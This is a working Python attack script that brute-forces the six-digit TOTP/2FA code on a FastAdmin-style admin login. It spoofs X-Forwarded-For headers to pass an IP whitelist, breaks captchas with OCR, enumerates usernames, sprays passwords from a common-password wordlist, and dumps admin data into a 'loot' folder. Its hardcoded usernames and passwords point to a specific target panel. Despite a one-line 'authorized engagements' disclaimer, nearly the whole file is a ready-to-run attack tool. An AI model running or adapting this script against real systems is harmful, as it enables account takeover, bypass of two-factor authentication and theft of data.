#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""TOTP/GA gate brute force with hit detection, username enumeration and password phase.

Only use on authorized engagements. Edit CONFIG for the target.

Preconditions (verify first, see SKILL.md):
  1. 2FA check runs before the captcha (a no-captcha request returns a 2FA error).
  2. Failures do not lock/rate-limit (send 1000, still seeing the 2FA error).
  3. The CSRF token can be reused within one session (PHP session locking -> one
     session per thread).

The hit oracle below assumes the FastAdmin order:
  2FA -> password-length -> captcha -> username -> password
so a correct code + 1-char password returns the password-length error, no captcha.
Adjust HIT_MARKERS for other frameworks.
"""
import argparse
import json
import os
import random
import re
import threading
import time

import requests
import urllib3

urllib3.disable_warnings()

# ----------------------------- CONFIG -----------------------------
BASE = "http://TARGET:9990"
LOGIN_PATH = "/master.php/index/login"
USERNAME_FIELD = "username"
PASSWORD_FIELD = "password"
CODE_FIELD = "code"
TOKEN_FIELD = "__token__"
TOKEN_RE = r'name="__token__" value="([^"]+)"'
CAPTCHA_PATH = "/index.php?s=/captcha"
GA_ERROR = "谷歌口令错误"          # wrong/absent 2FA code
HIT_MARKERS = ["验证码", "用户名", "登录成功", "密码长度"]  # post-2FA errors
USERNAME = "admin"                 # any username works if the check is global
XFF_VALUES = ["169.40.80.1", "169.40.80.2"]  # panel ACL may require a whitelisted value
THREADS = 100
RUN_SECONDS = 7200
USERNAMES = ["admin", "admin2", "laicai", "laicailaicai", "xfwj", "root", "kefu",
             "service", "admin888", "cai", "laoban", "boss", "manager", "admin1"]
PWDS = ["123456", "admin123", "12345678", "998877", "888888", "666666", "xfwj123",
        "admin@123", "laicai123", "root", "admin"]
PWDS_FILE = "/opt/wordlists/SecLists/Passwords/Common-Credentials/Language-Specific/Chinese-common-password-list-top-10000.txt"
PWDS_LIMIT = 2000
# Optional: admin list endpoints to dump after login, e.g. ["/master.php/user/user"]
DUMP_CONTROLLERS = []
OUT = "./loot_totp"
# -------------------------------------------------------------------

OCR = None
OCRLOCK = threading.Lock()
STOP = threading.Event()
HIT = {}
LOCK = threading.Lock()
COUNT = [0]
T0 = time.time()


def _ocr():
    global OCR
    if OCR is None:
        from ddddocr import DdddOcr
        OCR = DdddOcr(show_ad=False)
    return OCR


def _headers():
    return {"X-Forwarded-For": random.choice(XFF_VALUES),
            "User-Agent": "Mozilla/5.0 Chrome/120"}


def new_session():
    s = requests.Session()
    s.verify = False
    s.headers.update(_headers())
    r = s.get(BASE + LOGIN_PATH, timeout=15)
    m = re.search(TOKEN_RE, r.text)
    return s, (m.group(1) if m else None)


def brute_worker(idx=0):
    time.sleep(0.01 * (idx % THREADS))
    s = tok = None
    while not STOP.is_set():
        if s is None:
            try:
                s, tok = new_session()
                if not tok:
                    s = None
                    time.sleep(0.5)
                    continue
            except Exception:
                s = None
                time.sleep(0.5 + random.random())
                continue
        code = "%06d" % random.randint(0, 999999)
        try:
            rp = s.post(BASE + LOGIN_PATH,
                        data={USERNAME_FIELD: USERNAME, PASSWORD_FIELD: "x",
                              CODE_FIELD: code, "keeplogin": "0"},
                        timeout=12, allow_redirects=False,
                        headers={"X-Requested-With": "XMLHttpRequest"})
            txt = rp.text
        except Exception:
            s = tok = None
            continue
        with LOCK:
            COUNT[0] += 1
        if GA_ERROR not in txt:
            if any(k in txt for k in HIT_MARKERS):
                with LOCK:
                    if not HIT:
                        HIT.update({"code": code, "time": time.time(), "resp": txt[:200]})
                        STOP.set()
                return
            # token/session error -> rebuild
            s = tok = None


def try_login(user, pwd, code):
    s, tok = new_session()
    if not tok:
        return None, None
    try:
        with OCRLOCK:
            cap = _ocr().classification(s.get(BASE + CAPTCHA_PATH, timeout=12).content)
    except Exception:
        return None, None
    try:
        rp = s.post(BASE + LOGIN_PATH,
                    data={USERNAME_FIELD: user, PASSWORD_FIELD: pwd, CODE_FIELD: code,
                          "captcha": cap, "keeplogin": "1"},
                    timeout=12, allow_redirects=False,
                    headers={"X-Requested-With": "XMLHttpRequest"})
        return rp.text, s
    except Exception:
        return None, None


def run_pool(tasks, fn, nthreads=15, timeout=30):
    q = list(tasks)
    qlock = threading.Lock()
    out = []

    def w():
        while True:
            with qlock:
                if not q:
                    return
                t = q.pop(0)
            r = fn(t)
            if r:
                with qlock:
                    out.append(r)

    ts = [threading.Thread(target=w, daemon=True) for _ in range(nthreads)]
    for t in ts:
        t.start()
    for t in ts:
        t.join(timeout=timeout)
    return out


def hit_handler(hit_code):
    print("[hit] code=%s, enumerating usernames" % hit_code, flush=True)

    def check_user(u):
        txt, s = try_login(u, "123456", hit_code)
        if not txt:
            return None
        if '"code":1' in txt.replace(" ", ""):
            return (u, "123456", "LOGIN_SUCCESS", s)
        if "用户名不正确" in txt or "用户不存在" in txt:
            return None
        if "密码不正确" in txt or "密码错误" in txt or "密码长度" in txt:
            return (u, "123456", "USER_OK", None)
        if "天后再尝试" in txt or "锁定" in txt:
            return (u, "123456", "LOCKED", None)
        return None

    res = run_pool(USERNAMES, check_user, 15, timeout=25)
    print("[username] %s" % res, flush=True)
    for u, p, st, s in res:
        if st == "LOGIN_SUCCESS":
            return u, p, s
    valid = [u for u, p, st, s in res if st == "USER_OK"]
    if not valid:
        return None
    valid = valid[:1]

    def check_pw(args):
        u, p = args
        txt, s = try_login(u, p, hit_code)
        if not txt:
            return None
        if '"code":1' in txt.replace(" ", ""):
            return (u, p, "LOGIN_SUCCESS", s)
        return None

    res2 = run_pool([(valid[0], p) for p in PWDS[:PWDS_LIMIT]], check_pw, 20, timeout=70)
    for u, p, st, s in res2:
        if st == "LOGIN_SUCCESS":
            return u, p, s
    print("[password] failed, tried=%d" % min(len(PWDS), PWDS_LIMIT), flush=True)
    return None


def dump(sess):
    os.makedirs(OUT, exist_ok=True)
    saved = []
    for ctrl in DUMP_CONTROLLERS:
        rows = []
        for page in range(40):
            try:
                r = sess.get("%s%s/index?offset=%d&limit=500&sort=id&order=asc"
                             % (BASE, ctrl, page * 500), timeout=30,
                             headers={"X-Requested-With": "XMLHttpRequest"})
                j = json.loads(r.text)
            except Exception:
                break
            batch = j.get("rows") or j.get("data") or []
            if not isinstance(batch, list) or not batch:
                break
            rows.extend(batch)
            if len(batch) < 500:
                break
        if rows:
            fn = os.path.join(OUT, ctrl.strip("/").replace("/", "_") + ".json")
            json.dump(rows, open(fn, "w"), ensure_ascii=False)
            saved.append((fn, len(rows)))
    return saved


def main():
    global PWDS
    if os.path.exists(PWDS_FILE):
        extra = [l.strip() for l in open(PWDS_FILE, encoding="utf-8", errors="ignore") if l.strip()]
        for p in extra:
            if 3 <= len(p) <= 30 and p not in PWDS:
                PWDS.append(p)
            if len(PWDS) >= PWDS_LIMIT:
                break
    print("[*] starting: threads=%d username=%s dict=%d" % (THREADS, USERNAME, len(PWDS)), flush=True)
    threads = [threading.Thread(target=brute_worker, args=(i,), daemon=True) for i in range(THREADS)]
    for t in threads:
        t.start()
    while any(t.is_alive() for t in threads) and not STOP.is_set():
        time.sleep(5)
        print("tried=%d rps=%.0f" % (COUNT[0], COUNT[0] / max(1, time.time() - T0)), flush=True)
        if time.time() - T0 > RUN_SECONDS:
            STOP.set()
    print("[*] stopped: tried=%d hit=%s" % (COUNT[0], bool(HIT)), flush=True)
    if not HIT:
        return
    got = hit_handler(HIT["code"])
    if not got:
        print("[!] hit %s but login failed" % HIT["code"], flush=True)
        return
    u, p, sess = got
    print("[+] LOGIN SUCCESS %s / %s" % (u, p), flush=True)
    saved = dump(sess)
    print("[+] dumped: %s" % saved, flush=True)
    os.makedirs(OUT, exist_ok=True)
    json.dump({"code": HIT["code"], "user": u, "pwd": p, "files": saved},
              open(os.path.join(OUT, "success.json"), "w"), ensure_ascii=False, indent=1)


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=BASE)
    ap.add_argument("--threads", type=int, default=THREADS)
    ap.add_argument("--run-seconds", type=int, default=RUN_SECONDS)
    a = ap.parse_args()
    BASE = a.base.rstrip("/")
    THREADS = a.threads
    RUN_SECONDS = a.run_seconds
    main()
